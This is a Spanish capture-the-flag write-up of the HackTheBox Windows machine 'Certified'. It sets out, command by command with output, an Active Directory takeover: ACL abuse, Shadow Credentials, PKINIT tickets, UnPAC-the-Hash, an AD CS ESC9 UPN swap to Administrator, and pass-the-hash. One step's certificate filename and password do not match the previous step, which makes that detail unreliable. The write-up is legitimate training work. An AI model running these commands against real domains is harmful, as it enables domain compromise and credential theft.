---
icon: windows
---

# Certified

### Resumen

#### Detalles

| Campo                 | Detalle        |
| --------------------- | -------------- |
| **Nombre**            | Certified      |
| **Sistema Operativo** | Windows        |
| **Plataforma**        | HackTheBox     |
| **Fecha**             | 05/12/2026     |
| **IP Objetivo**       | 10.129.231.186 |

#### Executive Summary

La máquina **Certified** es un Controlador de Dominio de `certified.htb` que se comprometió por completo partiendo de unas credenciales de bajo privilegio (`judith.mader:judith09`) entregadas al inicio, encadenando permisos mal delegados en Active Directory y una plantilla de certificados vulnerable en **AD CS**.

El usuario `judith.mader` tenía el permiso `WriteOwner` sobre el grupo `Management`, lo que permitió apropiarse del grupo, darse permisos para modificar sus miembros y añadirse a él. El grupo `Management` tenía `GenericWrite` sobre la cuenta de servicio `management_svc`, de modo que se añadió una **Shadow Credential** a esa cuenta, se obtuvo un TGT con el certificado generado y se accedió por WinRM como `management_svc`.

A su vez, `management_svc` tenía `GenericAll` sobre `ca_operator`, el único usuario con derecho de inscripción en la plantilla `CertifiedAuthentication`, vulnerable a **ESC9**. Se cambió temporalmente el UPN de `ca_operator` a `Administrator`, se solicitó un certificado con esa plantilla y se usó para autenticarse como **Administrator** y obtener su hash NT.

**Impacto:** compromiso total del dominio, incluyendo acceso como Administrator al Controlador de Dominio, debido a ACLs delegadas de forma insegura entre usuarios, grupos y cuentas de servicio, y a una plantilla de certificados sin la extensión de seguridad que vincula el certificado a la cuenta.

#### Técnicas

* Active Directory Enumeration (BloodHound)
* SMB Enumeration
* RPC Enumeration
* User Enumeration
* ACL Abuse (WriteOwner, GenericWrite, GenericAll)
* Shadow Credentials (msDS-KeyCredentialLink)
* Pass-the-Ticket
* UnPAC-the-Hash
* ADCS Abuse (ESC9)
* Pass-the-Hash

### Information Gathering

#### Port Scanning

##### TCP

Port discovering y detección de servicios y versiones

```bash
sudo nmap -sSVC -Pn -n -vv --min-rate 5000 -p- 10.129.231.186 -oG allServices.grep -oN fullscan
```

| Puerto     | Servicio    | Versión                                                                                        |
| ---------- | ----------- | ---------------------------------------------------------------------------------------------- |
| 53/tcp     | domain      | Simple DNS Plus                                                                                |
| 88/tcp     | kerberos    | Microsoft Windows Kerberos                                                                     |
| 135/tcp    | msrpc       | Microsoft Windows RPC                                                                          |
| 139/tcp    | netbios     | Microsoft Windows netbios-ssn                                                                  |
| 389/tcp    | ldap        | Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name) |
| 445/tcp    | smb         |                                                                                                |
| 464/tcp    | kpasswd5    |                                                                                                |
| 593/tcp    | ncacn\_http | Microsoft Windows RPC over HTTP 1.0                                                            |
| 636/tcp    | ldaps       | Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name) |
| 3268/tcp   | ldap        | Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name) |
| 3269/tcp   | ldaps       | Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name) |
| 5985/tcp   | winrm       | Microsoft HTTPAPI httpd 2.0 (SSDP\|UPnP)                                                       |
| 9389/tcp   | mc-nmf      | .NET Message Framing                                                                           |
| 49667+/tcp | msrpc       | Microsoft Windows RPC                                                                          |

El conjunto DNS + Kerberos + LDAP + SMB identifica la máquina como Controlador de Dominio de `certified.htb`.

#### Enumeration

##### SMB / RPC

Identificación del host

```bash
nxc smb 10.129.231.186
```

```
[*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:certified.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
```

Se probaron las credenciales iniciales contra todos los servicios. Son válidas para SMB y LDAP, pero no para WinRM.

```bash
nxcspray all 10.129.231.186 -u 'judith.mader' -p 'judith09'
```

<figure><img src="../../../.gitbook/assets/Validación de credenciales.png" alt="Validación de credenciales"><figcaption><p>Credenciales de judith.mader válidas para SMB y LDAP, no para WinRM</p></figcaption></figure>

Enumeración de usuarios del dominio

```bash
nxc smb 10.129.231.186 -u 'judith.mader' -p 'judith09' --users
```

<figure><img src="../../../.gitbook/assets/Usuarios del dominio.png" alt="Usuarios del dominio"><figcaption><p>Usuarios del dominio enumerados con nxc</p></figcaption></figure>

**Usuarios enumerados**:

* Administrator
* Guest
* krbtgt
* judith.mader
* management\_svc
* ca\_operator
* alexander.huges
* harry.wilson
* gregory.cameron

Política de contraseñas

```bash
nxc smb 10.129.231.186 -u 'judith.mader' -p 'judith09' --pass-pol
```

```
Minimum password length: 7
Password Complexity Flags: 000000
Account Lockout Threshold: None
```

* Longitud mínima de 7 caracteres y sin complejidad
* Las cuentas no se bloquean por intentos fallidos

Recursos compartidos (solo los recursos por defecto, sin nada de interés)

```bash
nxc smb 10.129.231.186 -u 'judith.mader' -p 'judith09' --shares
```

```
 Share           Permissions            Remark
 -----           -----------            ------
 ADMIN$                                 Remote Admin
 C$                                     Default share
 IPC$            READ                   Remote IPC
 NETLOGON        READ                   Logon server share
 SYSVOL          READ                   Logon server share
```

Con `rpcclient` se confirmaron los mismos usuarios y se enumeraron los grupos del dominio, entre los que destaca el grupo no estándar `Management`.

```bash
rpcclient -U 'judith.mader' -p 'judith09' 10.129.231.186
```

```
rpcclient $> enumdomgroups
...
group:[DnsUpdateProxy] rid:[0x44e]
group:[Management] rid:[0x450]
```

Dado que la contraseña de `judith.mader` sigue el patrón `<nombre><número de dos cifras>`, se generó un diccionario con ese patrón para el resto de usuarios y se probó contra SMB sin éxito.

```python
nombres = []

with open("users.txt", "r") as usersfile:
    for line in usersfile.readlines():
        if "." in line:
            nombres.append(line.split(".")[0])

with open("wordlist.txt", "a") as wordlistoutput:
    for nombre in nombres:
        for i in range(1, 10):
            wordlistoutput.write(f"{nombre}{i:02d}\n")
```

```bash
python3 wordlist_maker.py
nxc smb 10.129.231.186 -u users.txt -p wordlist.txt
```

##### Kerberos

Se validaron los usuarios con `kerbrute`

```bash
kerbrute -users users.txt -domain certified.htb
```

```
[*] Valid user => management_svc
[*] Valid user => ca_operator
[*] Valid user => alexander.huges
[*] Valid user => harry.wilson
[*] Valid user => gregory.cameron
```

Se intentó AS-REP Roasting sin éxito: ningún usuario tiene `UF_DONT_REQUIRE_PREAUTH`.

```bash
GetNPUsers.py certified.htb/ -usersfile users.txt -request -dc-ip 10.129.231.186
```

La cuenta `management_svc` tiene un SPN y se obtuvo su TGS (**Kerberoasting**), pero no fue posible crackearlo con `rockyou.txt` y la regla `best64`.

```bash
GetUserSPNs.py 'certified.htb'/'judith.mader':'judith09' -request
```

```
$krb5tgs$23$*management_svc$CERTIFIED.HTB$certified.htb/management_svc*$b81562ca...
```

```bash
hashcat -m 13100 -a 0 krb_management_svc.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

##### LDAP / BloodHound

Recolección de datos del dominio para BloodHound

```bash
nxc ldap 10.129.231.186 -u 'judith.mader' -p 'judith09' -d certified.htb --bloodhound -c All --dns-server 10.129.231.186
```

* `judith.mader` tiene `WriteOwner` sobre el grupo `Management`
* `Management` tiene `GenericWrite` sobre el usuario `management_svc`

<figure><img src="../../../.gitbook/assets/BloodHound judith.mader.png" alt="BloodHound judith.mader"><figcaption><p>WriteOwner de judith.mader sobre Management y GenericWrite de Management sobre management_svc</p></figcaption></figure>

**Resultado:** Se identifica un camino desde `judith.mader` hasta `management_svc` a través del grupo `Management`.

### Explotación

#### Foothold

* **Vulnerabilidad:** ACL Abuse (`WriteOwner` sobre `Management` > `GenericWrite` sobre `management_svc`) + Shadow Credentials
* **Exploit:** `owneredit.py`, `dacledit.py`, `net rpc`, `pywhisker`, `PKINITtools`, `evil-winrm`
* **Procedimiento:**

1. **Se cambia el propietario del grupo `Management`**: con `WriteOwner` se asigna a `judith.mader` como propietaria del grupo (antes lo era `Domain Admins`).

```bash
owneredit.py -action write -new-owner 'judith.mader' -target 'Management' 'certified.htb'/'judith.mader':'judith09'
```

```
[*] - sAMAccountName: Domain Admins
[*] OwnerSid modified successfully!
```

2. **Se otorga `WriteMembers` sobre el grupo**: como propietaria, `judith.mader` puede modificar la DACL del grupo y darse permiso para gestionar sus miembros.

```bash
dacledit.py -action 'write' -rights 'WriteMembers' -principal 'judith.mader' -target 'Management' 'certified.htb'/'judith.mader':'judith09'
```

```
[*] DACL backed up to dacledit-20261205-012844.bak
[*] DACL modified successfully!
```

3. **Se añade `judith.mader` al grupo `Management`**: así hereda el `GenericWrite` del grupo sobre `management_svc`.

```bash
net rpc group addmem "Management" "judith.mader" -U judith.mader%judith09 -S 10.129.231.186
```

4. **Shadow Credentials sobre `management_svc`**: con `GenericWrite` se escribe una nueva clave en el atributo `msDS-KeyCredentialLink` de la cuenta, lo que permite autenticarse como ella con un certificado propio.

```bash
pywhisker -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add"
```

```
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: f1F6Oyq8.pfx
[*] Must be used with password: c8BgWNNvEO5KPcvQHilV
```

Se obtuvo el certificado `f1F6Oyq8.pfx` con la contraseña `c8BgWNNvEO5KPcvQHilV`

5. **Se solicita un TGT con el certificado (PKINIT)**: no es posible usar el certificado directamente en WinRM porque el puerto 5986 (WinRM sobre SSL) no está expuesto, así que se pide un TGT de `management_svc`.

```bash
gettgtpkinit.py certified.htb/management_svc -cert-pfx f1F6Oyq8.pfx -pfx-pass 'c8BgWNNvEO5KPcvQHilV' management_svc.ccache
```

```
INFO     AS-REP encryption key (you might need this later):
INFO     ffaf78639cfcf80f748bc9c13e0c6a3b2475b496fe75e065d4a5b7c26ad1980d
INFO     Saved TGT to file
```

Se obtuvo el TGT `management_svc.ccache` y la clave AS-REP `ffaf78639cfcf80f748bc9c13e0c6a3b2475b496fe75e065d4a5b7c26ad1980d`

6. **Pass-the-Ticket por WinRM**: se accede como `management_svc` con el TGT.

```bash
evil-winrm -i 10.129.231.186 -u 'management_svc' -K management_svc.ccache -r certified.htb
```

* **Evidencia:** (`user.txt`)

<figure><img src="../../../.gitbook/assets/user.txt.png" alt="user.txt"><figcaption><p>Flag user.txt como management_svc</p></figcaption></figure>

#### Privesc

* **Vulnerabilidades:** ACL Abuse (`GenericAll` de `management_svc` sobre `ca_operator`) + Shadow Credentials > ADCS ESC9 (plantilla `CertifiedAuthentication` sin extensión de seguridad)
* **Exploit:** `PKINITtools`, `pywhisker`, `certipy`, `evil-winrm`
* **Reference**: https://github.com/ly4k/Certipy/wiki (sección ESC9)

En BloodHound se observa que `management_svc` tiene `GenericAll` sobre `ca_operator`.

<figure><img src="../../../.gitbook/assets/BloodHound management_svc.png" alt="BloodHound management_svc"><figcaption><p>GenericAll de management_svc sobre ca_operator</p></figcaption></figure>

1. **UnPAC-the-Hash de `management_svc`**: con el TGT y la clave AS-REP se recupera el hash NT de la cuenta, para poder usarla con herramientas que no aceptan tickets.

```bash
export KRB5CCNAME=management_svc.ccache
getnthash.py -key ffaf78639cfcf80f748bc9c13e0c6a3b2475b496fe75e065d4a5b7c26ad1980d certified.htb/management_svc
```

```
Recovered NT Hash
a091c1832bcdd4677c28b5a6a1295584
```

Se obtuvo el hash NT de `management_svc`: `a091c1832bcdd4677c28b5a6a1295584`

2. **Shadow Credentials sobre `ca_operator`**: se repite la técnica usando el `GenericAll` de `management_svc`.

```bash
pywhisker -d "certified.htb" -u 'management_svc' -H 'a091c1832bcdd4677c28b5a6a1295584' --target "ca_operator" --action "add"
```

```
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: kXjbovAk.pfx
[*] Must be used with password: xJQSHUetW8AkiKyQ0YE3
```

3. **TGT y hash NT de `ca_operator`**: igual que en el Foothold, se solicita un TGT con el certificado y se recupera el hash NT.

```bash
gettgtpkinit.py certified.htb/ca_operator -cert-pfx I78YtDUF.pfx -pfx-pass 'CQFQeZExdPqxlPp6llG4' ca_operator.ccache
```

```
INFO     AS-REP encryption key (you might need this later):
INFO     f237d17299ee8bf2998a35c7ae5c6b347a9e894eea18b49b89cf3f6da86cfbda
INFO     Saved TGT to file
```

```bash
export KRB5CCNAME="$PWD/ca_operator.ccache"
getnthash.py -key f237d17299ee8bf2998a35c7ae5c6b347a9e894eea18b49b89cf3f6da86cfbda certified.htb/ca_operator
```

```
Recovered NT Hash
cc8147f790c91200a3e02c2ebc65f9fb
```

Se obtuvo el hash NT de `ca_operator`: `cc8147f790c91200a3e02c2ebc65f9fb`

(`ca_operator` no pertenece al grupo `Remote Management Users`, por lo que no puede conectarse por WinRM)

4. **Enumeración de AD CS**: se buscan plantillas vulnerables con las credenciales de `ca_operator`.

```bash
certipy find -u ca_operator@certified.htb -hashes 'cc8147f790c91200a3e02c2ebc65f9fb' -target dc01.certified.htb -dc-ip 10.129.231.186
```

<figure><img src="../../../.gitbook/assets/Certipy ESC9.png" alt="Certipy ESC9"><figcaption><p>Plantilla CertifiedAuthentication vulnerable a ESC9</p></figcaption></figure>

Se identificó la plantilla `CertifiedAuthentication` de la CA `certified-DC01-CA`, vulnerable a **ESC9**: no incluye la extensión de seguridad con el SID del solicitante, permite autenticación de cliente y `ca_operator` es el único usuario con derecho de inscripción. Como el DC no puede comprobar el SID, asocia el certificado a la cuenta indicada en el UPN.

5. **Se cambia el UPN de `ca_operator` a `Administrator`**: con el `GenericAll` de `management_svc`.

```bash
certipy account update -u 'management_svc@certified.htb' -hashes 'a091c1832bcdd4677c28b5a6a1295584' -user 'ca_operator' -upn 'Administrator'
```

```
    userPrincipalName                   : Administrator
[*] Successfully updated 'ca_operator'
```

6. **Se solicita un certificado como `ca_operator` con la plantilla vulnerable**: el certificado emitido lleva el UPN `Administrator`.

```bash
certipy req -u 'ca_operator@certified.htb' -hashes 'cc8147f790c91200a3e02c2ebc65f9fb' -ca 'certified-DC01-CA' -template 'CertifiedAuthentication'
```

```
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Wrote certificate and private key to 'administrator.pfx'
```

7. **Se restaura el UPN original de `ca_operator`**: así, al autenticarse con el certificado, el UPN `Administrator` ya no coincide con `ca_operator` y el DC lo resuelve a la cuenta real de **Administrator**.

```bash
certipy account update -u 'management_svc@certified.htb' -hashes 'a091c1832bcdd4677c28b5a6a1295584' -user 'ca_operator' -upn 'ca_operator@certified.htb'
```

```
    userPrincipalName                   : ca_operator@certified.htb
[*] Successfully updated 'ca_operator'
```

8. **Autenticación con el certificado**: se obtiene el hash NT de `Administrator`.

```bash
certipy auth -pfx administrator.pfx -domain certified.htb -dc-ip 10.129.231.186
```

Se obtuvo el hash NT de `Administrator`: `0d5b49608bbce1751f708748f67e2d34`

9. **Pass-the-Hash por WinRM** como `Administrator`.

```bash
evil-winrm -i 10.129.231.186 -u 'Administrator' -H '0d5b49608bbce1751f708748f67e2d34'
```

* **Evidencia:** (`root.txt`)

<figure><img src="../../../.gitbook/assets/root.txt.png" alt="root.txt"><figcaption><p>Flag root.txt como Administrator</p></figcaption></figure>
